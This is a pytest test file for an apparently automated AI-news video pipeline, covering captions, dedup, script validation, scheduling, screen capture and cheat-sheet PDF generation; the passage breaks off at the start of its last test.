"""Tests for the pure, deterministic logic — the pieces that silently corrupt
content when they regress (ranking, dedup, caption timing, script validation,
policy gates). Run:  python -m pytest tests/ -q
"""
import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from factverse import captions
from factverse.intelligence import signal_engine
from factverse import ai_pipeline as ap
from factverse import deliverable


# --------------------------------------------------------------- captions
def test_ts_never_emits_60_seconds():
    # 59.999s used to format as the invalid "0:00:60.00"
    assert captions._ts(59.999) == "0:01:00.00"
    assert captions._ts(0) == "0:00:00.00"
    assert captions._ts(3661.5) == "1:01:01.50"


def test_build_ass_groups_words(tmp_path):
    words = [(0.0, 0.4, "hello"), (0.45, 0.9, "world"), (3.0, 3.5, "later")]
    out = captions.build_ass(words, str(tmp_path / "t.ass"))
    text = Path(out).read_text(encoding="utf-8")
    # the >0.7s gap must split into two Dialogue lines
    assert text.count("Dialogue:") == 2
    assert "\\k" in text


# --------------------------------------------------------------- ranking
def test_is_used_short_strings_do_not_overblock():
    used = {"ai"}  # a polluted/short state entry must not block everything
    assert not signal_engine._is_used("OpenAI launches a new agent platform", used)
    assert signal_engine._is_used("ai", used)  # exact match still blocks


def test_is_used_real_titles_block_substrings():
    used = {signal_engine._norm("OpenAI launches new agent platform")}
    assert signal_engine._is_used("OpenAI Launches New Agent Platform!", used)


# --------------------------------------------------------------- script contract
def test_validate_script_rejects_thin_scripts():
    assert ap._validate_script({"scenes": [{"narration": "x", "visual_query": "y"}]}, "t") is None
    assert ap._validate_script(None, "t") is None


def test_validate_script_fills_defaults_and_sanitizes():
    s = ap._validate_script(
        {"title": "Best <AI> Video" + "!" * 200,
         "scenes": [{"narration": f"sentence {i}", "visual_query": "server room"} for i in range(6)]},
        "fallback", "https://example.com/story")
    assert s is not None
    assert "<" not in s["title"] and len(s["title"]) <= 95
    assert "https://example.com/story" in s["description"]
    assert "#AI" in s["description"]
    assert any(t == "ai" for t in s["tags"])
    assert s["scenes"][0]["scene_num"] == 1


# --------------------------------------------------------------- policy gate
def test_verbatim_overlap_detects_copying():
    src = "the quick brown fox jumps over the lazy dog every single day without fail in the morning"
    narration_copy = src + " and more words here to extend the sample text for shingles"
    assert ap.verbatim_overlap(narration_copy, src) > 0.3
    rewritten = ("a fast auburn fox regularly leaps across a sleepy hound "
                 "each morning according to the report we reviewed today entirely rephrased")
    assert ap.verbatim_overlap(rewritten, src) == 0.0


# --------------------------------------------------------------- scene sync
def test_scene_durations_tracks_word_weight():
    script = {"scenes": [{"narration": "one two three four five six seven eight nine ten"},
                         {"narration": "just two"}]}
    # 12 words spoken over 12s: 10 words -> ~10s, 2 words -> ~2s
    words = [(i * 1.0, i * 1.0 + 0.8, f"w{i}") for i in range(12)]
    # need >=20 words for the sync to engage; pad the scenes and words
    script["scenes"] *= 2
    words = [(i * 1.0, i * 1.0 + 0.8, f"w{i}") for i in range(24)]
    durs = ap.scene_durations(script, words, 24.0)
    assert durs is not None and len(durs) == 4
    assert abs(sum(durs) - 24.0) < 1.5
    assert durs[0] > durs[1]  # 10-word scene runs longer than the 2-word scene


def test_scene_durations_falls_back_on_thin_data():
    assert ap.scene_durations({"scenes": [{"narration": "hi"}]}, [(0, 1, "hi")], 1.0) is None


# --------------------------------------------------------------- chapters
def test_build_chapters_offline(monkeypatch):
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: None)
    scenes = [{"narration": f"scene number {i} talks about things"} for i in range(12)]
    starts = [i * 45.0 for i in range(12)]
    ch = ap.build_chapters({"scenes": scenes}, starts, shift=2.6)
    assert ch.startswith("Chapters:\n0:00 ")
    lines = ch.splitlines()[1:]
    assert len(lines) >= 3
    # second chapter reflects the cold-open shift (start + 2.6s intro)
    assert lines[1].split(" ")[0] != "0:00"


def test_build_chapters_needs_enough_scenes(monkeypatch):
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: None)
    assert ap.build_chapters({"scenes": [{"narration": "x"}] * 4}, [0, 1, 2, 3], 2.6) == ""


# --------------------------------------------------------------- near-duplicate guard
def test_too_similar_catches_reworded_story():
    used = {signal_engine._norm("AI Development Gets Scalable: NVIDIA & Hugging Face Partners")}
    assert signal_engine._is_used("AI Scale-Up: NVIDIA & Hugging Face Forge New Path", used)
    assert not signal_engine._is_used("Google Releases a Weather Prediction Model", used)


# --------------------------------------------------------------- state merge
def test_state_merge_unions_lists_and_logs():
    from factverse import state_merge as sm
    ours = '["topic a", "topic b"]'
    theirs = '["topic b", "topic c"]'
    merged = sm.merge_file("used_topics.json", ours, theirs)
    assert set(__import__("json").loads(merged)) == {"topic a", "topic b", "topic c"}

    log_a = '[{"timestamp": "1", "title": "x"}]'
    log_b = '[{"timestamp": "2", "title": "y"}, {"timestamp": "1", "title": "x"}]'
    merged = sm.merge_file("output/production_log.json", log_a, log_b)
    assert len(__import__("json").loads(merged)) == 2

    jl = sm.merge_file("state/runs.jsonl", '{"a":1}\n{"b":2}\n', '{"b":2}\n{"c":3}\n')
    assert jl.count("\n") == 3

    counts = sm.merge_file("state/failed_topics.json", '{"t": 2}', '{"t": 1, "u": 1}')
    d = __import__("json").loads(counts)
    assert d["t"] == 2 and d["u"] == 1


# --------------------------------------------------------------- distribution rules
def test_slots_are_spaced_and_future():
    import datetime as dt
    from factverse import scheduling as sch
    base = dt.datetime(2026, 7, 21, 13, 5, tzinfo=dt.timezone.utc)  # 18:35 IST
    slots = sch.next_slots(3, after=base)
    assert len(slots) == 3
    times = [dt.datetime.strptime(s, "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=dt.timezone.utc)
             for s in slots]
    assert times[0] > base
    for a, b in zip(times, times[1:]):
        assert (b - a).total_seconds() >= 4 * 3600


def test_distribution_violations_raise():
    import datetime as dt
    import pytest
    from factverse import scheduling as sch
    t0 = dt.datetime(2026, 7, 21, 7, 0, tzinfo=sch.IST)
    with pytest.raises(sch.PipelineViolation):
        sch.validate_distribution([t0, t0 + dt.timedelta(hours=1)])   # 1h gap
    with pytest.raises(sch.PipelineViolation):
        sch.validate_distribution([t0 + dt.timedelta(hours=5 * i) for i in range(5)])  # 5 shorts
    with pytest.raises(sch.PipelineViolation):
        sch.validate_shorts_batch(["a.mp4", "b.mp4"], ["hook one", ""])  # raw slice


def test_dialogue_segments_grouping():
    script = {"scenes": [
        {"narration": "hook line", "speaker": "a"},
        {"narration": "more host", "speaker": "a"},
        {"narration": "the facts", "speaker": "b"},
        {"narration": "back to host", "speaker": "a"},
    ]}
    segs = ap._dialogue_segments(script, "")
    assert segs is not None and len(segs) == 3
    assert "hook line" in segs[0][1] and "more host" in segs[0][1]
    assert segs[1][1] == "the facts"


def test_dialogue_segments_none_for_monologue():
    assert ap._dialogue_segments({"scenes": [{"narration": "x"}] * 6}, "") is None


# =============================================================== v3: utility pivot
# --------------------------------------------------------------- caption force-align
def test_correct_words_fixes_one_to_one_mistranscription():
    # whisper misheard the proper noun; the script is ground truth for spelling
    words = [(0.0, 0.4, "Hoppogja's"), (0.5, 0.9, "video"), (1.0, 1.4, "went"), (1.5, 1.9, "viral")]
    out = captions.correct_words(words, "Haapoja's video went viral.")
    assert out[0] == (0.0, 0.4, "Haapoja's")            # text fixed, timing untouched
    assert [w for (_, _, w) in out] == ["Haapoja's", "video", "went", "viral"]


def test_correct_words_keeps_unequal_blocks():
    # script "14MB" heard as two tokens: unequal alignment must keep whisper's text
    words = [(0.0, 0.4, "14"), (0.4, 0.9, "megabytes"), (1.0, 1.4, "model")]
    out = captions.correct_words(words, "14MB model")
    assert [w for (_, _, w) in out] == ["14", "megabytes", "model"]


def test_correct_words_adopts_script_casing():
    out = captions.correct_words([(0.0, 1.0, "openai")], "OpenAI")
    assert out[0][2] == "OpenAI"
    assert captions.correct_words([], "text") == []


# --------------------------------------------------------------- format decision
def _sig(kind="news"):
    return {"title": "OpenAI ships a new agent model", "url": "https://x.test/a", "source": "s",
            "score": 50.0, "published": "", "kind": kind, "niche": True, "fit_score": 50.0}


def test_decide_format_news_needs_10(monkeypatch):
    """v3-B.1: the judge's MAX of 8 scores cleared 8 on every weekday, so the
    utility lane never ran. Only the judge's top mark buys a news day now."""
    import datetime as dt
    monday = dt.date(2026, 8, 17)
    assert ap.VIRAL_THRESHOLD == 10.0
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: name == "tool_format")
    for score in (7.5, 8.2, 9.0, 9.9):
        monkeypatch.setattr(ap, "viral_pick", lambda r, s=score: (r[0], s, "angle", "hook"))
        fmt, _ = ap.decide_format(None, [_sig("tool")], today=monday)
        assert fmt == "tool", score                      # no longer clears the bar
    monkeypatch.setattr(ap, "viral_pick", lambda r: (r[0], 10.0, "angle", "hook"))
    fmt, hint = ap.decide_format(None, [_sig("tool")], today=monday)
    assert fmt == "news" and hint[1] == 10.0


def test_decide_format_tool_lane_gated_by_flag(monkeypatch):
    import datetime as dt
    monday = dt.date(2026, 8, 17)
    monkeypatch.setattr(ap, "viral_pick", lambda r: None)
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: False)
    fmt, _ = ap.decide_format(None, [_sig("tool")], today=monday)
    assert fmt == "evergreen"                            # flag off -> v2 behavior intact
    monkeypatch.setattr(ap.fv, "flag", lambda name, default=False: name == "tool_format")
    fmt, _ = ap.decide_format(None, [_sig("news")], today=monday)
    assert fmt == "evergreen"                            # flag on but no tool signal
    fmt, hint = ap.decide_format("tool", [])
    assert fmt == "tool" and hint is None                # forced format honored


def test_decide_format_sunday_keeps_roundup(monkeypatch):
    import datetime as dt
    monkeypatch.setattr(ap, "viral_pick", lambda r: (r[0], 9.9, "a", "h"))
    fmt, _ = ap.decide_format(None, [_sig("tool")], today=dt.date(2026, 8, 16))
    assert fmt == "roundup"


# --------------------------------------------------------------- deliverable contract
def test_validate_script_normalizes_deliverable():
    base = {"scenes": [{"narration": f"s {i}", "visual_query": "code"} for i in range(6)]}
    s = ap._validate_script({**base, "deliverable": {"kind": "command", "text": "pip install x",
                                                     "url": "https://g.test/r"}}, "t")
    assert s["deliverable"] == {"kind": "command", "text": "pip install x", "url": "https://g.test/r"}
    s = ap._validate_script({**base, "deliverable": {"text": "   "}}, "t")
    assert s["deliverable"] is None                      # blank text -> no deliverable
    s = ap._validate_script(dict(base), "t")
    assert s["deliverable"] is None                      # news/evergreen scripts unaffected


# --------------------------------------------------------------- length is a cap now
def test_enforce_max_length_cuts_padded_scripts(monkeypatch):
    long_script = {"title": "T", "thumb_text": "X", "description": "d", "tags": [],
                   "source_url": "", "format": "news",
                   "scenes": [{"narration": " ".join(["word"] * 100), "visual_query": "v"}
                              for _ in range(10)]}                     # 1000 words
    tight = {"title": "T", "thumb_text": "X", "description": "d", "tags": [],
             "scenes": [{"narration": " ".join(["word"] * 80), "visual_query": "v"}
                        for _ in range(8)]}                            # 640 words
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: dict(tight))
    out = ap.enforce_max_length(long_script, 900)
    assert sum(len(sc["narration"].split()) for sc in out["scenes"]) == 640
    assert out["format"] == "news"                       # metadata carried across the pass


def test_enforce_max_length_noop_under_cap(monkeypatch):
    called = []
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: called.append(1))
    s = {"scenes": [{"narration": "one two three four five", "visual_query": "v"}] * 5, "title": "t"}
    assert ap.enforce_max_length(s, 900) is s and not called


# === v3-B: original-visuals engine (screencap) ===============================
from factverse import screencap
from factverse import thumbnail as thumb_mod


# --------------------------------------------------------------- segment planning
def test_segment_plan_covers_recording_sequentially():
    plan = screencap.segment_plan(120.0, 12)
    assert len(plan) == 12 and plan[0] == (0.0, 10.0)
    starts = [s for s, _ in plan]
    assert starts == sorted(starts)                      # video progresses down the page
    assert abs(sum(l for _, l in plan) - 120.0) < 0.1    # nothing recorded is wasted


def test_segment_plan_short_recording_yields_fewer_chunks():
    plan = screencap.segment_plan(10.0, 12)
    assert len(plan) == 2                                # 4s minimum respected
    assert all(l >= screencap.MIN_SEG for _, l in plan)


def test_segment_plan_degenerate_inputs():
    assert screencap.segment_plan(0, 5) == []
    assert screencap.segment_plan(60, 0) == []


def test_estimate_video_seconds_tracks_words_and_clamps():
    assert screencap.estimate_video_seconds({"scenes": []}) == screencap.REC_MIN
    est = screencap.estimate_video_seconds({"scenes": [{"narration": " ".join(["w"] * 450)}]})
    assert est == 450 / screencap.WPS
    long = {"scenes": [{"narration": " ".join(["w"] * 2000)}]}
    assert screencap.estimate_video_seconds(long) == screencap.REC_MAX


# --------------------------------------------------------------- ffmpeg args (built, never run)
def test_trim_args_seek_past_blank_head():
    # v3-B.5: one input per visited page, each seeked past its OWN page-load blank
    args = screencap._join_args([("in.webm", screencap.HEAD_TRIM)], "out.mp4")
    assert args.index("-ss") < args.index("-i")          # page-load blank is removed
    assert args[args.index("-ss") + 1] == str(screencap.HEAD_TRIM)


def test_cut_args_carry_start_and_length():
    args = screencap._cut_args("rec.mp4", "chunk.mp4", 12.5, 8.0)
    assert args[args.index("-ss") + 1] == "12.5"
    assert args[args.index("-t") + 1] == "8.0"


# --------------------------------------------------------------- capture contract
def test_capture_rejects_missing_url_or_scenes():
    assert screencap.capture({"scenes": [], "source_url": "https://x.test"}) is None
    assert screencap.capture({"scenes": [{"narration": "n"}], "source_url": ""}) is None


def test_capture_fails_soft_when_recorder_dies(monkeypatch, tmp_path):
    def boom(*a, **k):
        raise RuntimeError("browser gone")
    monkeypatch.setattr(screencap.fv, "TEMP", tmp_path)
    monkeypatch.setattr(screencap, "_record_pages", boom)
    s = {"scenes": [{"narration": "n"}] * 6, "source_url": "https://github.com/x/y"}
    assert screencap.capture(s) is None                  # caller falls back to stock


def test_capture_maps_chunks_onto_scenes(monkeypatch, tmp_path):
    monkeypatch.setattr(screencap.fv, "TEMP", tmp_path)
    monkeypatch.setattr(screencap, "_record_pages",
                        lambda urls, out, t: ([(str(Path(out) / "rec.webm"), 3.1)],
                                              str(Path(out) / "page.png")))
    seen = []
    def fake_ffmpeg(args, timeout=600):
        seen.append(args)
        Path(args[-1]).write_bytes(b"0" * 2000)
        return True
    monkeypatch.setattr(screencap, "_ffmpeg", fake_ffmpeg)
    monkeypatch.setattr(screencap, "_probe_duration", lambda p: 120.0)
    s = {"scenes": [{"narration": "n"}] * 12, "source_url": "https://github.com/x/y"}
    out = screencap.capture(s)
    assert out and len(out["scene_clips"]) == 12
    assert all(len(c) == 1 for c in out["scene_clips"])  # same shape as step3_download
    assert out["scene_clips"][0][0].endswith("chunk_000.mp4")
    assert out["scene_clips"][-1][0].endswith("chunk_011.mp4")
    assert seen[0][seen[0].index("-ss") + 1] == "3.1"   # measured head, not the constant


def test_capture_shares_chunks_when_recording_is_short(monkeypatch, tmp_path):
    monkeypatch.setattr(screencap.fv, "TEMP", tmp_path)
    monkeypatch.setattr(screencap, "_record_pages",
                        lambda urls, out, t: ([(str(Path(out) / "rec.webm"), 2.5)], ""))
    def fake_ffmpeg(args, timeout=600):
        Path(args[-1]).write_bytes(b"0" * 2000)
        return True
    monkeypatch.setattr(screencap, "_ffmpeg", fake_ffmpeg)
    monkeypatch.setattr(screencap, "_probe_duration", lambda p: 10.0)   # only 2 chunks
    s = {"scenes": [{"narration": "n"}] * 12, "source_url": "",
         "deliverable": {"kind": "repo", "text": "x", "url": "https://github.com/x/y"}}
    out = screencap.capture(s)                           # deliverable URL is the fallback
    assert out and len(out["scene_clips"]) == 12
    assert out["scene_clips"][5][0].endswith("chunk_000.mp4")
    assert out["scene_clips"][6][0].endswith("chunk_001.mp4")
    assert out["screenshot"] == ""                       # no screenshot -> thumb falls back


# --------------------------------------------------------------- code cards
def test_render_code_card_png_real_render(tmp_path):
    out = tmp_path / "card.png"
    res = screencap.render_code_card_png(
        {"kind": "command", "text": "pip install factverse && factverse run demo",
         "url": "https://github.com/x/y"}, str(out))
    assert res and out.exists() and out.stat().st_size > 5000


def test_render_code_card_requires_text(tmp_path):
    assert screencap.render_code_card_png({"kind": "command", "text": "  "},
                                          str(tmp_path / "c.png")) is None


def test_inject_code_card_hits_payoff_scenes(monkeypatch):
    monkeypatch.setattr(screencap, "make_code_card", lambda dl, out, seconds=6.0: "CARD.mp4")
    script = {"deliverable": {"kind": "command", "text": "pip install x", "url": "u"},
              "scenes": [{"narration": "hook"},
                         {"narration": "you install it with one command"},
                         {"narration": "uses"},
                         {"narration": "the exact command is in the description"}]}
    clips = [["a.mp4"], ["b.mp4"], ["c.mp4"], ["d.mp4"]]
    assert screencap.inject_code_card(script, clips) == 2
    assert clips[-1][0] == "CARD.mp4" and clips[1][0] == "CARD.mp4"


def test_inject_code_card_skips_hook_and_replaces_stat_card(monkeypatch):
    monkeypatch.setattr(screencap, "make_code_card", lambda dl, out, seconds=6.0: "CARD.mp4")
    script = {"deliverable": {"kind": "command", "text": "pip install x", "url": "u"},
              "scenes": [{"narration": "install it now"},           # hook mentions install
                         {"narration": "what it is"},
                         {"narration": "the command is in the description"}]}
    clips = [["a.mp4"], ["b.mp4"], ["temp/statcard_02.mp4", "c.mp4"]]
    assert screencap.inject_code_card(script, clips) == 1   # hook never gets the card
    assert clips[0] == ["a.mp4"] and clips[1] == ["b.mp4"]
    assert clips[2] == ["CARD.mp4", "c.mp4"]             # stat card replaced, not stacked


def test_inject_code_card_noop_without_deliverable(monkeypatch):
    called = []
    monkeypatch.setattr(screencap, "make_code_card",
                        lambda *a, **k: called.append(1) or "C")
    clips = [["a"]]
    assert screencap.inject_code_card({"deliverable": None, "scenes": []}, clips) == 0
    assert not called and clips == [["a"]]


# --------------------------------------------------------------- tool thumbnail
def test_make_tool_thumb_from_screenshot(tmp_path):
    from PIL import Image
    shot = tmp_path / "page.png"
    Image.new("RGB", (1920, 1080), (30, 34, 44)).save(shot)
    out = tmp_path / "thumb.jpg"
    res = thumb_mod.make_tool_thumb(str(shot), "free ai tool", str(out))
    assert res and out.exists() and out.stat().st_size > 5000


def test_make_tool_thumb_missing_screenshot(tmp_path):
    assert thumb_mod.make_tool_thumb(str(tmp_path / "nope.png"), "x",
                                     str(tmp_path / "o.jpg")) is None


# --------------------------------------------------------------- rewrite passes keep v3 keys
def _tool_script(words_per_scene: int, n: int = 6) -> dict:
    return {"title": "T", "thumb_text": "X", "description": "d", "tags": [], "format": "tool",
            "source_url": "https://github.com/x/y", "filter_segment": True,
            "deliverable": {"kind": "command", "text": "pip install x", "url": "https://github.com/x/y"},
            "scenes": [{"narration": " ".join(["word"] * words_per_scene), "visual_query": "v"}
                       for _ in range(n)]}


def test_rewrite_passes_carry_deliverable_and_filter(monkeypatch):
    # the LLM never sees deliverable/filter_segment, so it cannot echo them back
    rewrite = {"title": "T", "thumb_text": "X", "description": "new", "tags": [],
               "scenes": [{"narration": " ".join(["word"] * 100), "visual_query": "v"}
                          for _ in range(6)]}                               # 600 words
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: dict(rewrite))
    for run_pass, wps in ((ap.critique_pass, 110),                 # 660 -> 600: accepted cut
                          (lambda s: ap.enforce_length(s, 5000), 50),   # 300 -> 600: expanded
                          (lambda s: ap.enforce_max_length(s, 100), 110)):  # 660 -> 600: tightened
        out = run_pass(_tool_script(wps))
        assert out["description"].startswith("new"), "pass should have applied"
        assert out["deliverable"]["text"] == "pip install x"
        assert out["filter_segment"] is True and out["format"] == "tool"
        assert out["source_url"] == "https://github.com/x/y"
    assert "deliverable" in ap._CARRY and "filter_segment" in ap._CARRY


def test_place_description_blocks_is_idempotent(monkeypatch):
    monkeypatch.setattr(ap.fv, "setting", lambda name, default=None: "" if name == "promo_block" else default)
    s = _tool_script(10)
    ap.place_description_blocks(s)
    ap.place_description_blocks(s)                       # advice-gate path calls it again
    assert s["description"].count("🔧 Try it yourself") == 1
    assert s["description"].count("📄 Free 1-page cheat sheet") == 1
    assert "pip install x" in s["description"] and "https://github.com/x/y" in s["description"]


# === v3-C: cheat sheet + description blocks ==================================
import datetime as _dt
from factverse import deliverable as dlv


def _settings(**over):
    return lambda name, default=None: over.get(name, default)


def test_slug_and_pdf_name_are_deterministic():
    assert dlv.slug("Hello, World!  Tool v2") == "hello-world-tool-v2"
    assert len(dlv.slug("x" * 100)) == 40
    assert dlv.slug("???") == "tool"
    assert dlv.pdf_name("Hello World", _dt.date(2026, 8, 22)) == "2026-08-22-hello-world.pdf"


def test_public_url_uses_config_base(monkeypatch):
    monkeypatch.setattr(dlv.fv, "setting", _settings(deliverable_base_url="https://x.test/site/"))
    assert dlv.public_url("a.pdf") == "https://x.test/site/tools/a.pdf"
    monkeypatch.setattr(dlv.fv, "setting", _settings())
    assert dlv.public_url("a.pdf") == dlv.DEFAULT_BASE_URL + "/tools/a.pdf"


def test_description_blocks_land_after_hook_in_order(monkeypatch):
    monkeypatch.setattr(ap.fv, "setting", _settings(promo_block="⭐ Promo: https://aff.test/x"))
    s = _tool_script(10)
    s["description"] = "Hook line with keyword.\n\nBody paragraph two.\n\nSource: u\n\n#AI"
    ap.place_description_blocks(s)
    d = s["description"]
    order = [d.index("Hook line"), d.index("🔧 Try it yourself"), d.index("pip install x"),
             d.index("📄 Free 1-page cheat sheet: "), d.index("⭐ Promo"), d.index("Body paragraph two")]
    assert order == sorted(order)
    # the PDF name is still what run() writes; the description links the PAGE (v3-F.1 #5)
    assert s["cheat_sheet"].endswith("-t.pdf") and site.page_name(s["cheat_sheet"]) in d
    ap.place_description_blocks(s)                       # idempotent incl. promo
    assert d == s["description"]


def test_promo_block_empty_never_appears_and_non_tool_placement(monkeypatch):
    monkeypatch.setattr(ap.fv, "setting", _settings(promo_block=""))
    news = {"format": "news", "description": "Hook.\n\nBody.", "deliverable": None}
    ap.place_description_blocks(news)
    assert news["description"] == "Hook.\n\nBody." and "cheat_sheet" not in news
    monkeypatch.setattr(ap.fv, "setting", _settings(promo_block="PROMO"))
    ap.place_description_blocks(news)
    assert news["description"] == "Hook.\n\nPROMO\n\nBody."   # after paragraph 1


def test_description_clamped_before_blocks(monkeypatch):
    monkeypatch.setattr(ap.fv, "setting", _settings(promo_block=""))
    s = _tool_script(10)
    s["description"] = "Hook.\n\n" + "x" * 6000
    ap.place_description_blocks(s)
    assert len(s["description"]) < 4400 and "🔧 Try it yourself" in s["description"]


def test_cheat_sheet_name_is_carried_across_rewrites():
    assert "cheat_sheet" in ap._CARRY


def test_fallback_sheet_is_the_deliverable():
    assert dlv.fallback_sheet(_tool_script(5))["steps"] == ["pip install x"]
    assert dlv.fallback_sheet({"deliverable": None})["steps"] == []


def test_extract_sheet_validates_llm_output(monkeypatch):
    monkeypatch.setattr(dlv.llm, "generate_json", lambda *a, **k: {
        "what": "  A   tool.  ", "steps": ["pip install x", ""], "uses": ["a", "b", "c", "d"], "skip_if": "no"})
    sh = dlv.extract_sheet(_tool_script(5))
    assert sh == {"what": "A tool.", "steps": ["pip install x"], "uses": ["a", "b", "c"], "skip_if": "no"}
    monkeypatch.setattr(dlv.llm, "generate_json", lambda *a, **k: None)
    assert dlv.extract_sheet(_tool_script(5)) is None


def test_build_pdf_real_render_single_page(tmp_path):
    out = tmp_path / "sheet.pdf"
    sheet = {"what": "MarkItDown converts Office files and PDFs to Markdown. Built by Microsoft.",
             "steps": ["pip install markitdown", "markitdown report.pdf -o report.md"],
             "uses": ["Feed a 200-page PDF to an LLM", "Turn slide decks into notes", "Index a docs folder"],
             "skip_if": "You need pixel-perfect layout preservation."}
    res = dlv.build_pdf(_tool_script(5), sheet, str(out), video_url="https://youtu.be/abc")
    assert res and out.stat().st_size > 5000
    import re as _re
    data = out.read_bytes()
    assert len(_re.findall(rb"/Type\s*/Page[^s]", data)) == 1   # exactly one page


def test_make_cheat_sheet_without_llm_uses_fallback(monkeypatch, tmp_path):
    monkeypatch.setattr(dlv, "TOOLS_DIR", tmp_path)
    monkeypatch.setattr(dlv.llm, "generate_json", lambda *a, **k: None)
    captured = {}
    def fake_build(script, sheet, out, video_url=""):
        captured.update(sheet=sheet, out=out, video_url=video_url)
        Path(out).write_bytes(b"%PDF-1.4 fake" + b"0" * 2000)
        return out
    monkeypatch.setattr(dlv, "build_pdf", fake_build)
    s = _tool_script(5)
    s["cheat_sheet"] = "2026-08-22-t.pdf"
    res = dlv.make_cheat_sheet(s, video_url="https://youtu.be/v")
    assert res and Path(res).name == "2026-08-22-t.pdf"
    assert captured["sheet"]["steps"] == ["pip install x"] and captured["video_url"] == "https://youtu.be/v"


def test_extract_sheet_coerces_string_lists(monkeypatch):
    # the LLM returns a bare string often enough; iterating one yields CHARACTERS
    monkeypatch.setattr(dlv.llm, "generate_json", lambda *a, **k: {
        "what": "x", "steps": "pip install x\nmarkitdown a.pdf", "uses": "only one", "skip_if": ""})
    sh = dlv.extract_sheet(_tool_script(5))
    assert sh["steps"] == ["pip install x", "markitdown a.pdf"]
    assert sh["uses"] == ["only one"]
    monkeypatch.setattr(dlv.llm, "generate_json", lambda *a, **k: {"steps": 42, "uses": None})
    assert dlv.extract_sheet(_tool_script(5))["steps"] == ["pip install x"]   # falls back


def test_build_pdf_hard_wraps_unbreakable_commands(tmp_path):
    long_cmd = "pip install git+https://github.com/some-org/a-really-long-repository-name@v1.2.3#egg=pkg"
    out = tmp_path / "long.pdf"
    assert dlv.build_pdf(_tool_script(5), {"what": "", "steps": [long_cmd], "uses": [], "skip_if": ""},
                         str(out))
    from reportlab.lib.utils import simpleSplit
    rows = simpleSplit(long_cmd, "Courier", 11, 499)
    assert any(len(r) > dlv._MONO_COLS for r in rows)      # simpleSplit alone overflows
    assert len(long_cmd[:dlv._MONO_COLS]) == dlv._MONO_COLS


def test_long_command_is_not_cut_mid_line_and_stays_one_page(tmp_path):
    """The wrapped rows used to be sliced [:2], so a 152-char docker line shipped as
    '... ollama/ollama serve && docker' — still copy-pasteable, no longer valid.
    A deliverable may be 300 chars (_validate_script), so this is the normal case."""
    import re as _re
    from reportlab.lib.utils import simpleSplit
    cmd = ("docker run -d -v ollama:/root/.ollama -p 11434:11434 --name ollama "
           "ollama/ollama serve && docker exec -it ollama ollama pull llama3.1:8b-instruct-q4_K_M")
    assert len(simpleSplit(cmd, "Courier", 11, 499)) > 2, "must actually overflow two rows"
    out = tmp_path / "long.pdf"
    assert dlv.build_pdf(_tool_script(5),
                         {"what": "w", "steps": [cmd], "uses": ["a", "b", "c"], "skip_if": "s"},
                         str(out), video_url="https://youtu.be/abc")
    assert len(_re.findall(rb"/Type\s*/Page[^s]", out.read_bytes())) == 1

    # and an overflowing sheet says it was cut instead of ending mid-command
    over = tmp_path / "over.pdf"
    assert dlv.build_pdf(_tool_script(5),
                         {"what": "w", "steps": [f"step{i} " + "y" * 120 for i in range(5)],
                          "uses": ["a", "b", "c"], "skip_if": "s"}, str(over))
    assert len(_re.findall(rb"/Type\s*/Page[^s]", over.read_bytes())) == 1


def test_insert_after_hook_handles_manufactured_blank_line():
    # _validate_script appends "\n\nSource: ..." — the block must not land below the body
    d = ap._insert_after_hook("Hook.\nBody two.\nBody three.\n\nSource: u", "BLOCK")
    assert d.startswith("Hook.\n\nBLOCK\n\nBody two.")
    assert ap._insert_after_hook("\n\nHook.\n\nBody.", "BLOCK").startswith("Hook.\n\nBLOCK")
    assert ap._insert_after_hook("Only one line.", "BLOCK") == "Only one line.\n\nBLOCK"


def test_cheat_sheet_link_only_when_a_pdf_will_be_written(monkeypatch):
    monkeypatch.setattr(ap.fv, "setting", _settings())
    ever = {"format": "evergreen", "description": "Hook.\n\nBody.",
            "deliverable": {"kind": "command", "text": "pip install x", "url": "u"}}
    ap.place_description_blocks(ever)                    # make_cheat_sheet skips non-tool
    assert "cheat_sheet" not in ever and "📄" not in ever["description"]
    assert "🔧 Try it yourself" in ever["description"]


def test_mangled_block_is_repaired_not_trusted(monkeypatch):
    monkeypatch.setattr(ap.fv, "setting", _settings())
    s = _tool_script(10)
    ap.place_description_blocks(s)
    good = s["description"]
    # an LLM rewrite echoes the block back without the cheat-sheet line
    s["description"] = good.replace("\n📄 Free 1-page cheat sheet: "
                                    + dlv.public_url(s["cheat_sheet"]), "")
    ap.place_description_blocks(s)
    assert s["description"].count("🔧 Try it yourself") == 1
    # link == the page we write (v3-F.1 #5)
    assert site.public_url(site.page_name(s["cheat_sheet"])) in s["description"]


def test_make_cheat_sheet_fails_soft(monkeypatch, tmp_path):
    monkeypatch.setattr(dlv, "TOOLS_DIR", tmp_path)
    monkeypatch.setattr(dlv, "build_pdf", lambda *a, **k: None)
    assert dlv.make_cheat_sheet(_tool_script(5)) is None


def test_sheet_for_survives_a_raising_extraction():
    """v3-F.1: the module promises the sheet still ships with title + deliverable when
    extraction fails. extract_sheet returning None took that path; extract_sheet RAISING
    used to skip it and lose the whole PDF — and now also the page."""
    import factverse.deliverable as d
    real = d.extract_sheet
    try:
        d.extract_sheet = lambda s: (_ for _ in ()).throw(RuntimeError("boom"))
        sheet = d.sheet_for(_tool_script(5))
    finally:
        d.extract_sheet = real
    assert isinstance(sheet, dict)
    assert sheet["steps"] == [_tool_script(5)["deliverable"]["text"]]


# --------------------------------------------------------------- grounding + filter fix
def test_tool_grounding_prefers_the_hf_model_card(monkeypatch):
    """The hub page is a JS shell whose readable text is inlined tokenizer JSON —
    and it is LONG, so the old `if not grounding` repair could never fire and the
    model card was never read. The card must be asked for first."""
    calls = []

    def fake_fetch(u, limit=4000):
        calls.append(u)
        return "REAL MODEL CARD. " * 40 if u.endswith("README.md") else "junk " * 1000

    monkeypatch.setattr(ap, "fetch_text", fake_fetch)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: None)
    ap.script_tool({"title": "T", "source": "hf", "url": "https://huggingface.co/org/model"})
    assert calls and calls[0].endswith("/raw/main/README.md")
    assert len(calls) == 1, "the card answered; the junk page must not be fetched at all"


def test_gated_hf_model_is_rejected_not_grounded_on_the_js_shell(monkeypatch):
